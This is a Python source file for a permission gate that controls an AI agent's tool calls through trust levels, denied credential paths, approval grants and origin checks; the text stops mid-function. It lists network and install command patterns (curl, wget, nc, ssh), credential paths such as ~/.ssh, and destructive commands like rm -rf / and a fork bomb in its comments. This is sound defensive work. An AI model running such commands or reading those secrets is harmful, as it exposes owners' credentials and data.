"""SecurityGate — permission checker wired into AgentLoop as permission_checker.

Sprint 4: implements the 4-level trust model from prometheus.yaml security config.
Sprint 11: adds audit logging + exfiltration detection.
Sprint TRUST-CONTEXT: ``origin`` parameter distinguishes user-initiated calls
(Telegram, CLI, Web — the user is in the loop and asked for this) from
background/automated calls (SENTINEL, GEPA, AutoDream, smoke-tests, cron —
no human sanction in the moment). User-initiated bash commands skip the
ExfiltrationDetector and the network/install approve-patterns; everything
else still applies for both origins (always-blocked patterns, denied_paths,
denied_commands, write_file workspace gate). The origin is derived from
``LoopContext.session_id`` per the convention at agent_loop.py:538.
Integrates with the permission_checker slot in LoopContext.
"""

from __future__ import annotations

import hashlib
import json
import logging
import math
import os
import re
import shutil
import time
import uuid
from collections.abc import Sequence
from dataclasses import dataclass
from pathlib import Path
from typing import Any

from prometheus.config.load import load_config_file
from prometheus.config.local_pairing import pairing_dir
from prometheus.config.paths import config_dir_path, data_dir_path
from prometheus.config.shipped_defaults import (
    resolve_denied_paths, resolve_workspace_root)
from prometheus.permissions.audit import AuditDecision, AuditLogger
from prometheus.permissions.computer_extent import (
    COMPUTER_ACTION_KIND,
    EXTENT_TERMS,
    SITE_TERM_INDEX,
    ComputerExtent,
)
from prometheus.permissions.computer_schema import SITE_UNKNOWN
from prometheus.permissions.exfiltration import ExfiltrationDetector
from prometheus.permissions.modes import PermissionMode, TrustLevel
# The ONE denied-path matcher. Imported from security/ (a leaf that checker
# may depend on) so the gate and the grep/glob prune layer share it — see
# _check_denied_path. security/ imports nothing from permissions/, so no cycle.
from prometheus.security.path_guard import denying_entry, file_identity

log = logging.getLogger(__name__)

#: One-shot deprecation notice for an approval queue whose
#: request_approval predates the arguments payload. Module-level so a
#: legacy queue does not log once per approval.
_LEGACY_APPROVAL_QUEUE_WARNED: bool = False

# ---------------------------------------------------------------------------
# Blocked command patterns (applied before prometheus.yaml denied_commands)
# ---------------------------------------------------------------------------

# WHAT IS LEFT HERE, AND WHY THE REST WENT
# ----------------------------------------
# This list was eight regexes over the command STRING. A sweep of all eight
# against benign input found seven produced false positives, and the eighth
# did not do what its name said:
#
#   rm -rf /            blocked `rm -rf /tmp/build` and `rm -rf <repo>/node_modules`
#   rm -rf ~            blocked `rm -rf ~/projects/scratch`
#   rm --no-preserve-root  blocked `echo "never use rm --no-preserve-root"`
#   mkfs\b              blocked `man mkfs`, `grep mkfs /etc/fstab`, `which mkfs`
#   dd if=.*of=/dev/    blocked `dd if=/dev/zero of=/dev/null bs=1M count=1`
#   > /dev/sda          blocked a doc string; MISSED /dev/sdb entirely
#   :(){ :|:& };:       not a literal — it compiles as an ALTERNATION with an
#                       empty group, so it matched the benign text ':{ :' and
#                       MISSED `:(){ :|:&};:`, one space away, and any bomb
#                       whose function is not named `:`
#
# Each was replaced by the mechanism that actually holds, rather than repaired:
#
#   mkfs, dd of=/dev/*, > /dev/sdX  -> the kernel. /dev is a synthetic tmpfs
#       remounted read-only (confinement.write_wrap_argv), so a device the
#       namespace does not carry cannot be created, and one it does carry is
#       not reachable without privileges the agent does not have.
#   fork bomb                       -> RLIMIT_NPROC on the bash subprocess.
#   a runaway single file           -> RLIMIT_FSIZE on the bash subprocess.
#   rm -rf at a root the agent MAY write -> _rm_targets_a_protected_root below,
#       which is the one gap no kernel mechanism closes.
#
#   chmod -R 777 /  -> DELETED, same justification as the rest. It blocked
#       `chmod -R 777 /tmp/scratch`, a path the agent may legitimately write,
#       and protected nothing: outside the writable set the kernel floor
#       refuses the mode change already (measured: `chmod` on ~/.bashrc leaves
#       644 unchanged), and inside it the pattern misses the relative spelling
#       (`cd / && chmod -R 777 .`) exactly as the rm one did.
#
#       NOT closed by this: chmod INSIDE the workspace is ungated by anything,
#       and nothing here inspects mode changes. That is a separate, still-open
#       gap — do not read this deletion as having addressed it.
#
# The list is now EMPTY, and that is the finding, not an oversight. Every
# entry it held was either a false positive over a benign string or a
# guarantee delegated to a substring; each one is replaced below or in the
# kernel. The structure stays because `denied_commands` is configurable policy
# and this is the floor beneath it — an operator adding a pattern here still
# gets one that no mode can waive.
_ALWAYS_BLOCKED_PATTERNS: list[str] = []

#: Roots that `rm -r` must never be pointed AT. Not their contents — the roots
#: themselves. `/` plus whatever this gate was configured with, plus the
#: agent's own state directory.
_EXTRA_PROTECTED_ROOTS: tuple[str, ...] = ("/", "~", "~/.prometheus")

#: `rm` with a recursive flag, in any of its spellings: -r, -R, -rf, -fr,
#: --recursive. Force is deliberately NOT required: `rm -r <root>` is the same
#: loss with one more keystroke.
_RM_CALL = re.compile(r"(?:^|[;&|]|\b(?:and|then|do)\b)\s*(rm\s+[^;&|]*)", re.I)
_RM_RECURSIVE_FLAG = re.compile(r"(?:^|\s)-(?:-recursive\b|[A-Za-z]*[rR])")

# ---------------------------------------------------------------------------
# Path locations denied REGARDLESS of configuration — the structural floor.
#
# The exact counterpart of _ALWAYS_BLOCKED_PATTERNS above, and it exists for
# the same reason. `denied_commands` was safe when absent because that list is
# hardcoded and applied first; `denied_paths` was not, so an absent key meant
# an empty list and `read_file ~/.ssh/id_rsa` succeeded. A boundary supplied
# entirely by config is a boundary that disappears when nobody writes the
# config (CROSS-CUTTING §5 — prefer a property that cannot be violated).
#
# NARROWER THAN THE SHIPPED LIST, and the line is CREDENTIAL vs POLICY —
# not "how few entries can we get away with".
#
# `/etc`, `/sys` and `/boot` are policy: an operator may have a real reason to
# let an agent read /etc/hostname, so they arrive via SHIPPED_DENIED_PATHS
# where a config can override them. The floor holds the patterns that are
# credential-bearing BY CONSTRUCTION — private keys, GPG secrets, and env
# files carrying secrets. Nobody legitimately overrides "do not read the file
# whose purpose is to hold a secret".
#
# ⚠ THIS REVERSES AN EARLIER CALL IN #226, and the evidence is why. There I
# kept `.config/*/*env` OUT of the floor on the argument that a floor which
# cannot be switched off must stay as small as possible. The argument is sound
# in general and it lost to what happened: the deploy clone's live config —
# gitignored, so no PR can reach it — still carried the old `~`-relative
# entries, and `/root/.config/prometheus/env` stayed ALLOWED after #226
# landed. The half that was overridable is exactly the half that went stale.
# `.ssh` and `.gnupg` were immune precisely because they were floored.
#
# So the size of the floor is the wrong axis. The right one is whether an
# override could ever be legitimate, and for these three it cannot be.
#
# ⚠ ANY HOME, NOT JUST THE DAEMON'S. These were `~/.ssh` / `~/.gnupg`, and `~`
# expands to the home of whoever the daemon runs as — so `/root/.ssh` and
# `/home/<anyone-else>/.ssh` were ALLOWED BY THE GATE. Observed live on
# 2026-08-16: an agent grep at `~/.ssh` was denied, and the same grep at
# `/root/.ssh` passed the gate and failed only on an OS permission error. The
# OS is not the control; it happened to be holding a door the gate had left
# open, and it would not hold it for a readable key directory owned by a
# service account, or for a daemon running as root.
#
# The glob form rather than a literal `/root/.ssh`: enumerating the homes you
# happen to think of leaves the same defect one name over, which is the
# name-pattern trap this repo has now hit four times (`_PATH_SHAPED`, deleted
# in #214). `fnmatch`'s `*` spans `/` here — documented below as deliberate,
# "broader means MORE denied" — so `/*/.ssh` covers every home at any depth.
#
# ⚠ THE SAME-MAC PAIRING SECRET IS ONE OF THESE. ``<pairing dir>/pair.secret``
# (config/local_pairing.py) is what POST /api/pair/local trades for an OWNER
# device token when the request is loopback with a loopback Host and no Origin,
# and every agent on the same Mac is all three. ``read_file`` on it was ALLOW at
# AUTO trust, and a ``write_file`` of a value the agent chose would be traded
# just the same, so the directory is floored for reads AND writes: the macOS
# default and the Linux XDG default, any home. The shell's half is the Seatbelt
# profile (permissions/confinement.py); a directory moved by
# PROMETHEUS_LOCAL_PAIRING_DIR is added by the gate itself, like its config file.
#
# ⚠ SO IS THE DEVICE REGISTRY. ``<data dir>/devices.db`` (config/paths.py) says who
# may call the API (a sha256 of each token), who is an owner and which device may
# run desktop tasks, and the daemon reads it live: a row written by anything but
# the daemon is trusted at once. ``devices.db*`` covers its -wal, -shm and
# -journal files too (a planted -wal is replayed on the next open). Reads are
# floored with writes, as for the rest of this list; nothing an agent does needs
# either. A data directory moved by PROMETHEUS_DATA_DIR or PROMETHEUS_CONFIG_DIR is
# added by the gate itself, like the pairing directory. The shell's half is the
# Seatbelt profile and the AppArmor profile (permissions/confinement.py).
_ALWAYS_DENIED_PATHS: tuple[str, ...] = (
    "/*/.ssh",
    "/*/.gnupg",
    "/*/.config/*/*env",
    # The credentials folder, whole: `*env` named one file, and `env.bak-<date>`, the APNs signing key
    # (`AuthKey_<id>.p8`) and any token file beside it were readable. The configuration lives in ~/.prometheus.
    "/*/.config/prometheus",
    "/*/Library/Application Support/Prometheus/pairing",
    "/*/.local/share/prometheus/pairing",
    "/*/.prometheus/data/devices.db*",
    "/*/.prometheus/data/cron_jobs.json*",
    "/*/.prometheus/data/cron_history.jsonl*",
    "/*/.prometheus/data/cron_undelivered.jsonl*",
    "/*/.prometheus/data/cron_scheduler.pid*",
    # The machine's private keys (node.key signs the identity challenge, instance.key is the TLS key a paired
    # client pins) and the MCP store (servers the daemon starts at boot, outside the floor, with their own
    # credentials). A node directory moved by PROMETHEUS_NODE_DIR, and this process's data directory, are added
    # by the gate itself. The shell's half is permissions/confinement.py.
    "/*/.prometheus/node",
    "/*/.prometheus/data/mcp_servers.json*",
    # MCP OAuth tokens (mcp/oauth.py), and their temp side file.
    "/*/.prometheus/data/mcp_oauth.json*",
    # The xAI OAuth tokens (providers/xai_oauth.py), and their .tmp side file.
    "/*/.prometheus/xai_oauth.json*",
    # The ChatGPT SIWC OAuth tokens (providers/chatgpt_oauth.py), and their .tmp side file.
    "/*/.prometheus/chatgpt_oauth.json*",
    # The security gate's own audit store (audit.db with its -wal/-shm/-journal, permission_audit.jsonl), whole: it
    # holds the full reason of every safety-check refusal, which the model is shown only as "Blocked by a safety
    # check." (agent_loop, task/cron records, audit_query). The daemon writes and reads it itself, unconfined.
    "/*/.prometheus/data/security",
    # Per-bot persistent Chromium browser profiles (cookies, session storage, saved logins).
    # Floored for reads and writes across file tools, Seatbelt, AppArmor, and ACP outside agents.
    "/*/.prometheus/bots/*/browser-profile",
)

# ⚠ LAUNCH CONFIGURATION: refused for WRITES, whatever the mode, the workspace or a grant says. Reading stays
# allowed (nothing secret is in them). What the daemon runs, or binds a conversation to, from these:
# ``job-python/`` is first on PATH for the owner's cron jobs, which run outside the floor; ``lcm.db`` holds each
# conversation's workspace binding (its write area) and profile binding (its tool limits); ``config_pins.yaml`` is
# re-applied over the config at every boot, any key; an owner's restore writes what ``checkpoints/`` names. The
# daemon writes them itself; no file tool needs to. Moved directories are added by the gate, as above.
_ALWAYS_WRITE_DENIED_PATHS: tuple[str, ...] = (
    "/*/.prometheus/data/job-python",
    "/*/.prometheus/data/lcm.db*",
    "/*/.prometheus/data/bot_spend_ledger.db*",
    "/*/.prometheus/config_pins.yaml",
    "/*/.prometheus/checkpoints",
)

# ⚠ WHAT STARTS PROMETHEUS: refused for WRITES, whatever the mode, the workspace or a grant says; reading stays
# allowed. Its service files (the LaunchAgent plist, the systemd unit and its drop-in folder) and its install (a
# deploy's venv root and clone, a pipx or ``uv tool`` install). This process's own install, wherever it is
# (``sys.prefix``, the package folder), is added by the gate itself (``confinement.startup_dirs``). The owner's
# installers write them, unconfined; no file tool needs to. The shell's half is permissions/confinement.py.
_STARTUP_PATHS: tuple[str, ...] = (
    "/*/Library/LaunchAgents/com.oaralabs.prometheus.daemon.plist",
    "/*/.config/systemd/user/prometheus.service",
    "/*/.config/systemd/user/prometheus.service.d",
    "/*/prometheus-venvs",
    "/*/prometheus-deploy/scripts",
    "/*/prometheus-deploy/src",
    "/*/.local/share/pipx/venvs/oara-prometheus",
    "/*/.local/share/uv/tools/oara-prometheus",
)


def _this_process_startup() -> list[str]:
    """What starts THIS process, real paths: its service files wherever the installers' overrides put them, and its
    own install."""
    from prometheus.permissions.confinement import startup_dirs, startup_files

    return [*startup_files(), *startup_dirs()]


def _this_process_state(*, writes: bool) -> list[str]:
    """The floored paths THIS process uses, wherever PROMETHEUS_CONFIG_DIR, PROMETHEUS_DATA_DIR or
    PROMETHEUS_NODE_DIR put them, resolved: for reads and writes (*writes* False), or for writes only."""
    from prometheus.config.paths import lcm_db_path, node_dir_path
    from prometheus.permissions.confinement import (
        ACP_CLIENT_DIR_NAME,
        AUDIT_DIR_NAME,
        BOT_BROWSER_PROFILE_DIRNAME,
        CONFIG_LAUNCH_DIRS,
        CONFIG_LAUNCH_FILES,
        JOB_SHIM_DIR_NAME,
        MCP_OAUTH_NAME,
        MCP_STORE_NAME,
        CHATGPT_OAUTH_NAME,
        NODE_DIR_NAME,
        XAI_OAUTH_NAME,
    )

    cfg = config_dir_path().expanduser().resolve()
    data = data_dir_path().expanduser().resolve()
    if not writes:
        return [str(cfg / NODE_DIR_NAME), str(node_dir_path().expanduser().resolve()),
                str((Path.home() / ".prometheus" / ACP_CLIENT_DIR_NAME).resolve()),
                str(cfg / ACP_CLIENT_DIR_NAME),
                str(data / MCP_STORE_NAME) + "*", str(data / MCP_OAUTH_NAME) + "*",
                str(cfg / XAI_OAUTH_NAME) + "*", str(cfg / CHATGPT_OAUTH_NAME) + "*", str(data / AUDIT_DIR_NAME),
                str(cfg / "bots" / "*" / BOT_BROWSER_PROFILE_DIRNAME)]
    return [str(data / JOB_SHIM_DIR_NAME), str(lcm_db_path().expanduser().resolve()) + "*",
            str(data / "bot_spend_ledger.db") + "*",
            *(str(cfg / n) for n in (*CONFIG_LAUNCH_FILES, *CONFIG_LAUNCH_DIRS))]


def own_state_entries() -> list[str]:
    """Every path a write by the daemon ON SOMEONE ELSE'S SAY must never touch: the floor for reads and writes, the
    write floor, all of Prometheus's config directory (any home, and this process's), its data and node directories
    and pairing directory, and the config file it loaded. For a writer that runs unconfined and is steered by stored
    data (a checkpoint restore), so that the data cannot point it at Prometheus's own state."""
    from prometheus.config.paths import node_dir_path
    from prometheus.permissions.confinement import loaded_configs

    out = [*_ALWAYS_DENIED_PATHS, *_ALWAYS_WRITE_DENIED_PATHS, *_STARTUP_PATHS, *_this_process_startup(),
           "/*/.prometheus"]
    out += [str(p.expanduser().resolve()) for p in (config_dir_path(), data_dir_path(), node_dir_path(), pairing_dir())]
    out += list(loaded_configs())
    return list(dict.fromkeys(out))


def restore_refused_entries() -> list[str]:
    """What a checkpoint restore never writes: :func:`own_state_entries`, and what runs when the owner logs in,
    opens a shell or runs git (``confinement.session_start_paths``), so a restore cannot bring back a LaunchAgent or
    a startup-file line the owner deleted since the checkpoint. Kept apart from :func:`own_state_entries`, which
    also bounds what bots may read."""
    from prometheus.permissions.confinement import session_start_globs, session_start_paths

    files, dirs = session_start_paths(linux_dirs=True)
    return list(dict.fromkeys([*own_state_entries(), *files, *dirs, *session_start_globs()]))


def bot_owner_state_entries() -> list[str]:
    """Owner state roots denied to bot runs (except the active bot's own workspace).

    Uses the same machinery as :func:`_this_process_state` and :func:`own_state_entries`:
    covers all of ``~/.prometheus`` (any home and this process's home), the active
    config/data/node/pairing directories, loaded config files, and the owner's main
    wiki and Brain Vault roots.
    """
    from prometheus.config.paths import get_vault_root, get_wiki_root

    out: list[str] = [
        *own_state_entries(),
        str((Path.home() / ".prometheus").resolve()),
    ]
    for getter in (get_wiki_root, get_vault_root):
        try:
            root = getter()
            if root is not None:
                out.append(str(Path(root).expanduser().resolve()))
        except Exception:
            continue
    return list(dict.fromkeys(out))


def bot_read_main_allowed_targets() -> tuple[tuple[Path, ...], tuple[Path, ...]]:
    """Explicit read-only owner surfaces accessible to internal ``memory: read_main`` bots.

    Returns ``(allowed_files, allowed_dirs)`` covering ONLY main ``MEMORY.md``,
    ``USER.md``, the main wiki subtree, and the Brain Vault subtree — never
    other bots' workspaces (``~/.prometheus/bots/<other>/...``), raw SQLite
    stores (``data/lcm.db``, ``data/tasks.db``, ``data/devices.db``), cron
    files, or owner todos.
    """
    from prometheus.config.paths import get_vault_root, get_wiki_root

    files: list[Path] = []
    for base in (config_dir_path(), Path.home() / ".prometheus"):
        for fname in ("MEMORY.md", "USER.md"):
            try:
                p = (Path(base).expanduser() / fname).resolve()
                if p not in files:
                    files.append(p)
            except OSError:
                continue

    dirs: list[Path] = []
    for getter in (get_wiki_root, get_vault_root):
        try:
            root = getter()
            if root is not None:
                p = Path(root).expanduser().resolve()
                if p not in dirs:
                    dirs.append(p)
        except Exception:
            continue
    return tuple(files), tuple(dirs)


def _is_bot_read_main_allowed(
    resolved: Path,
    allowed_files: Sequence[Path],
    allowed_dirs: Sequence[Path],
) -> bool:
    """Return True iff *resolved* is one of the explicit read-only main-memory surfaces."""
    if resolved in allowed_files:
        return True
    return any(resolved == d or resolved.is_relative_to(d) for d in allowed_dirs)


def is_bot_owner_state_path(
    file_path: str | Path,
    entries: Sequence[str],
    scope: Any | None,
) -> str | None:
    """Return the matched owner-state entry if *file_path* lies in owner state outside *scope*'s workspace."""
    try:
        resolved = Path(file_path).expanduser().resolve()
    except (OSError, RuntimeError):
        return "<unresolvable>"
    if scope is not None and scope.contains_workspace_path(resolved):
        return None
    return denying_entry(str(resolved), entries)


def is_bot_read_denied_path(
    file_path: str | Path,
    entries: Sequence[str],
    scope: Any | None,
    *,
    allow_read_main: bool = False,
    read_main_files: Sequence[Path] = (),
    read_main_dirs: Sequence[Path] = (),
) -> str | None:
    """Fast per-path read check for bot runs (used by ``bot_owner_state_denial`` and tree walks)."""
    matched = is_bot_owner_state_path(file_path, entries, scope)
    if matched is None:
        return None
    if allow_read_main:
        try:
            resolved = Path(file_path).expanduser().resolve()
        except (OSError, RuntimeError):
            return "<unresolvable>"
        if _is_bot_read_main_allowed(resolved, read_main_files, read_main_dirs):
            return None
    return matched


def bot_owner_state_denial(file_path: str | Path, *, writes: bool) -> str | None:
    """Return a denial reason when the active bot run may not access *file_path*, else ``None``.

    * Non-bot runs always return ``None``.
    * Paths resolving strictly inside the active bot's validated workspace return ``None``.
    * Paths under :func:`bot_owner_state_entries`:
      - Writes are ALWAYS denied (even for ``read_main`` bots — no bot ever writes owner state).
      - Reads are denied for isolated bots, and for ``read_main`` bots are allowed ONLY on
        explicit main-memory surfaces (:func:`bot_read_main_allowed_targets`: ``MEMORY.md``,
        ``USER.md``, main wiki, Brain Vault). Other bots' workspaces, ``data/lcm.db``,
        ``data/tasks.db``, ``data/cron_jobs.json``, ``todos/``, and secret/credential files
        remain denied.
    * Malformed or unscoped bot runs fail closed (``active_bot_memory_scope() is None``).
    """
    from prometheus.engine.tool_context import (
        active_bot_memory_scope,
        bot_can_read_main_memory,
        is_bot_run_context,
    )

    if not is_bot_run_context():
        return None
    scope = active_bot_memory_scope()
    entries = bot_owner_state_entries()
    if writes:
        matched = is_bot_owner_state_path(file_path, entries, scope)
        if matched is None:
            return None
        return (
            f"Bot write denied: {file_path} is inside owner state ({matched!r}); "
            f"bots may only write inside their own workspace"
        )
    allow_rm = bot_can_read_main_memory()
    rm_files, rm_dirs = bot_read_main_allowed_targets() if allow_rm else ((), ())
    matched = is_bot_read_denied_path(
        file_path,
        entries,
        scope,
        allow_read_main=allow_rm,
        read_main_files=rm_files,
        read_main_dirs=rm_dirs,
    )
    if matched is None:
        return None
    return (
        f"Bot read denied: {file_path} is inside owner state ({matched!r}); "
        f"bots cannot read owner state or other bots' workspaces"
    )

# Tools that are always safe for read-only classification
_READONLY_TOOLS: frozenset[str] = frozenset(
    {"read_file", "grep", "glob", "bash_read"}
)

# ⚠ RETIRED — THE WORKSPACE BOUNDARY IS NO LONGER A LIST OF TOOL NAMES.
#
# This was `_APPROVE_TOOLS = {"write_file", "edit_file"}`, and the gate's own
# docstring promised that writes outside the workspace prompt for approval.
# Four registered tools write to arbitrary caller-supplied paths and were not
# on the list, so they crossed the boundary unprompted:
#
#     notebook_edit       path          rewrites any .ipynb
#     download_file       destination   writes a remote body to any local file
#     tts                 output_path   writes an audio file anywhere
#     youtube_transcript  save_to       writes a transcript anywhere
#
# The path was reaching the gate correctly the whole time — permissions/
# tool_paths.py already resolves each tool's own destination parameter. Only
# the *decision* was keyed on a name, so the gate knew the target and declined
# to rule on it.
#
# This is the FIFTH name enumeration to fail in this subsystem; path_schema.py
# records the first three and tool_paths.py the fourth. The boundary is now a
# property of the WRITE, declared per PARAMETER — see `_write_boundary_applies`
# and `permissions.path_schema.declared_path_access`.
#
# The constant is kept, empty, ONLY as the anchor for this note; nothing reads
# it. `test_write_boundary_is_a_property` fails the build if anything does.
_APPROVE_TOOLS: frozenset[str] = frozenset()

# Bash substrings that bump trust to APPROVE (network / destructive)
_APPROVE_BASH_PATTERNS: list[str] = [
    r"git\s+push",
    r"git\s+push\s+--force",
    r"\bcurl\b",
    r"\bwget\b",
    r"\bnc\b",
    r"\bssh\b",
    r"\bscp\b",
    r"\brsync\b",
    r"pip\s+install",
    r"npm\s+install",
]

# Trusted command patterns — auto-ALLOWed even at SYSTEM trust (background
# tasks / cron), so vetted long-running jobs can run without a human approver.
# Checked AFTER the always-blocked / denied / exfiltration gates, so this can
# never resurrect a blocked pattern.
#
# Intentionally EMPTY in source: trusted patterns reference infrastructure
# specifics (e.g. the GPU host for model downloads) that must not be hardcoded
# in the repo. Configure them via ``security.allowed_commands`` in the
# (gitignored) prometheus.yaml — see prometheus.yaml.default for the vetted
# model-download example that powers the download-model-to-gpu skill.
_TRUSTED_COMMAND_PATTERNS: list[str] = []

# A trusted command must be a SINGLE simple invocation. These metacharacters
# could chain a second command past the pattern match, so their presence
# disqualifies a command from the allowlist (defense-in-depth).
_TRUSTED_CMD_FORBIDDEN = re.compile(r"[;&|`\n]|\$\(")


def is_single_invocation(command: str) -> bool:
    """False for a command a remembered grant could never match: one that chains (; & |), substitutes ($( or a
    backtick) or spans lines. ``Grant.matches`` refuses these, so ``derive_grant`` must not offer to remember one."""
    return not _TRUSTED_CMD_FORBIDDEN.search(command)



# ---------------------------------------------------------------------------
# Origin classification
# ---------------------------------------------------------------------------

ORIGIN_USER = "user"
ORIGIN_SYSTEM = "system"

# Session-id prefixes / values that indicate a real human is in the loop.
# These match the convention documented at agent_loop.py:538-542
# (Telegram: "telegram:<chat_id>", Slack: "slack:<channel_id>", etc.).
_USER_SESSION_PREFIXES: tuple[str, ...] = (
    "telegram:", "slack:", "discord:", "matrix:", "signal:",
)
_USER_SESSION_LITERALS: frozenset[str] = frozenset({"cli", "web"})


def origin_from_session_id(session_id: str | None) -> str:
    """Classify a session_id as user-initiated or system/background.

    Returns ``"user"`` when a real human is in the loop (Telegram chat,
    CLI prompt, Web bridge, etc.) so they can sanction the next tool call.
    Returns ``"system"`` for anything else — the reserved ``"system"``
    sentinel, ``None``, SYMBIOTE/GEPA/SENTINEL UUIDs, smoke-tests,
    benchmarks, cron — none of which represent a present user.
    The default is ``"system"`` (the safer/stricter classification) for
    any unrecognized value.
    """
    if not session_id or session_id == "system":
        return ORIGIN_SYSTEM
    if session_id in _USER_SESSION_LITERALS:
        return ORIGIN_USER
    if any(session_id.startswith(p) for p in _USER_SESSION_PREFIXES):
        return ORIGIN_USER
    return ORIGIN_SYSTEM


def names_a_present_person(session_id: str) -> bool:
    """Whether *session_id* is a NAME :func:`origin_from_session_id` would read as a person present.

    For refusing a name, never for classifying a turn: a scoped device may not claim such an id
    (web/session_scope.py), because its turns run under their own session id and would otherwise be read as
    the owner's. It can only take trust away. A turn's origin comes from :func:`origin_from_session_id` at the
    reviewed call sites (tests/test_session_id_descriptive_only.py).
    """
    return session_id in _USER_SESSION_LITERALS or any(session_id.startswith(p) for p in _USER_SESSION_PREFIXES)


# ---------------------------------------------------------------------------
# Result type
# ---------------------------------------------------------------------------


#: The only words of a SAFETY decision (``PermissionDecision.safety``) any model-visible text may carry: the agent
#: loop's tool result, a refused background task, a refused cron job. The full reason is in the audit log.
SAFETY_CHECK_TEXT = "Blocked by a safety check."
#: Start of the reason for a hit on the operator's own ``denied_commands`` list. The operator chose those words, so
#: the model is shown the (capped) reason; every other floor refusal is a safety check and is not.
DENY_LIST_PREFIX = "Command matches deny list entry:"


def _is_safety_floor(reason: str) -> bool:
    """True for an always-blocked floor refusal (a blocked pattern, an rm of a protected root), not a deny-list hit."""
    return not reason.startswith(DENY_LIST_PREFIX)


@dataclass(frozen=True)
class PermissionDecision:
    """Result of a permission evaluation.

    Compatible with both:
    - agent_loop.py: uses .allowed / .requires_confirmation / .reason
    - acceptance test: uses .action ("ALLOW" | "DENY" | "APPROVE")
    """

    allowed: bool
    requires_confirmation: bool
    reason: str
    action: str  # "ALLOW" | "DENY" | "APPROVE"
    trust_level: TrustLevel = TrustLevel.AUTO
    #: Set by a SAFETY check (exfiltration, the always-blocked floor, the network/install approval patterns). The
    #: model is then told only that a safety check stopped the call: the detail would teach an injected instruction
    #: which spelling to avoid. The full reason still goes to the audit log, telemetry and the approval card.
    safety: bool = False

    @classmethod
    def allow(cls, reason: str = "", level: TrustLevel = TrustLevel.AUTO) -> PermissionDecision:
        return cls(allowed=True, requires_confirmation=False, reason=reason,
                   action="ALLOW", trust_level=level)

    @classmethod
    def approve(cls, reason: str = "", *, safety: bool = False) -> PermissionDecision:
        return cls(allowed=False, requires_confirmation=True, reason=reason,
                   action="APPROVE", trust_level=TrustLevel.APPROVE, safety=safety)

    @classmethod
    def deny(cls, reason: str, *, safety: bool = False) -> PermissionDecision:
        return cls(allowed=False, requires_confirmation=False, reason=reason,
                   action="DENY", trust_level=TrustLevel.BLOCKED, safety=safety)


# ---------------------------------------------------------------------------
# Approval grants — "stop asking me about THIS" (session or persistent)
# ---------------------------------------------------------------------------
#
# CC-style permission memory for the approval layer. When the operator answers
# an APPROVE prompt with a scoped yes (/approve session <id> or
# /approve always <id>), the gate records a GRANT derived from the pending
# request and auto-allows matching calls from then on.
#
# Ordering guarantee: grants are evaluated AFTER always-blocked patterns,
# denied_commands, denied_paths and exfiltration — the same position as the
# trusted-command allowlist — so a grant can NEVER resurrect a blocked call.
# It only silences calls that would otherwise have gone to APPROVE.

TOOL_TARGET_KIND = "tool_target"

_MCP_TARGET_KEYS = (
    "entity_id",
    "entity_ids",
    "target_id",
    "target_ids",
    "resource_id",
    "resource_ids",
    "target",
    "targets",
)


#: Target spellings that name more than one thing. Never remembered, whatever an extension says about them.
_WILDCARD_TARGETS = frozenset({"all", "none", "*"})
_WILDCARD_CHARS = frozenset("*?[];|")
#: Most bytes of an extension's preview carried on an approval card; a bigger one is replaced by a note.
_CARD_PREVIEW_MAX = 4096
#: Maximum nesting depth of an extension's preview object (root dict is depth 0).
_CARD_PREVIEW_MAX_DEPTH = 8
#: Maximum total JSON nodes (dicts, lists, keys/elements) allowed inside an extension preview.
_CARD_PREVIEW_MAX_NODES = 256
#: Maximum character length for any individual string value inside an extension preview.
_CARD_PREVIEW_MAX_STRING = 512
#: Maximum character length for any dict key inside an extension preview.
_CARD_PREVIEW_MAX_KEY = 128


def extract_mcp_tool_targets(arguments: dict[str, Any] | None) -> tuple[str, ...]:
    """The target ids an MCP call names, read from its ACTUAL arguments, for exact per-target grants.

    Fails closed, returning ``()`` (no ``tool_target`` grant can match, so the call is asked): targets under more
    than one of the known keys (``entity_id`` and ``targets`` together could act on both, and a grant checked
    against one would wave through the other), a value that is not a non-empty string or a list of them, or a
    value with surrounding whitespace (the server may trim it to another target's name).
    """
    if not isinstance(arguments, dict):
        return ()
    present = [k for k in _MCP_TARGET_KEYS if arguments.get(k) not in (None, "", [], ())]
    if len(present) != 1:
        return ()
    raw = arguments[present[0]]
    if isinstance(raw, str):
        vals: tuple[str, ...] = (raw,)
    elif isinstance(raw, (list, tuple)) and raw and all(isinstance(x, str) for x in raw):
        vals = tuple(raw)
    else:
        return ()
    if any(not v or v != v.strip() for v in vals):
        return ()
    return vals


def tool_target_args_digest(arguments: dict[str, Any] | None) -> str | None:
    """A digest of everything in an MCP call EXCEPT its target, or None when the call has no single target key.

    A ``tool_target`` grant holds it: a later call on the same target matches only with the same other
    arguments, key for key and value for value, so a different action (``service: unlock``), a broader selector
    (``area_id``) or a nested target cannot ride on a remembered approval. A digest, not the values: an argument
    can be a code or a secret, and the grant is written to the config file.
    """
    if not extract_mcp_tool_targets(arguments):
        return None
    assert isinstance(arguments, dict)
    key = next(k for k in _MCP_TARGET_KEYS if arguments.get(k) not in (None, "", [], ()))
    rest = {k: v for k, v in arguments.items() if k != key}
    # The target's key and shape are held too: ``entity_id`` and ``resource_ids`` may mean different things to the
    # server, and a grant made on one must not answer for the other.
    shape = {"key": key, "list": not isinstance(arguments[key], str), "rest": rest}
    try:
        canonical = json.dumps(shape, sort_keys=True, separators=(",", ":"), ensure_ascii=False, allow_nan=False)
    except (TypeError, ValueError):
        return None
    return hashlib.sha256(canonical.encode("utf-8")).hexdigest()


def _preview_target_ids(preview: dict[str, Any] | None) -> list[str] | None:
    """The target ids an extension's preview lists, or None when any device lacks a usable id or name."""
    if not isinstance(preview, dict) or not isinstance(preview.get("devices"), list):
        return None
    devices = preview["devices"]
    if not devices:
        return None
    ids: list[str] = []
    seen: set[str] = set()
    for dev in devices:
        if not isinstance(dev, dict):
            return None
        dev_id = dev.get("id")
        dev_name = dev.get("name")
        if not isinstance(dev_id, str) or not dev_id.strip():
            return None
        if not isinstance(dev_name, str) or not dev_name.strip():
            return None
        key = dev_id.strip()
        if key in seen:
            return None
        seen.add(key)
        ids.append(dev_id)
    return ids


def _inspect_preview_value(value: Any, *, depth: int, budget: list[int]) -> tuple[bool, bool]:
    """Validate preview JSON structure, depth, node budget, and finite numbers; track string-length bounds.

    Returns ``(structure_ok, strings_within_limit)``.
    """
    if depth > _CARD_PREVIEW_MAX_DEPTH:
        return False, False
    budget[0] += 1
    if budget[0] > _CARD_PREVIEW_MAX_NODES:
        return False, False
    if value is None or isinstance(value, (bool, int)):
        return True, True
    if isinstance(value, float):
        return math.isfinite(value), True
    if isinstance(value, str):
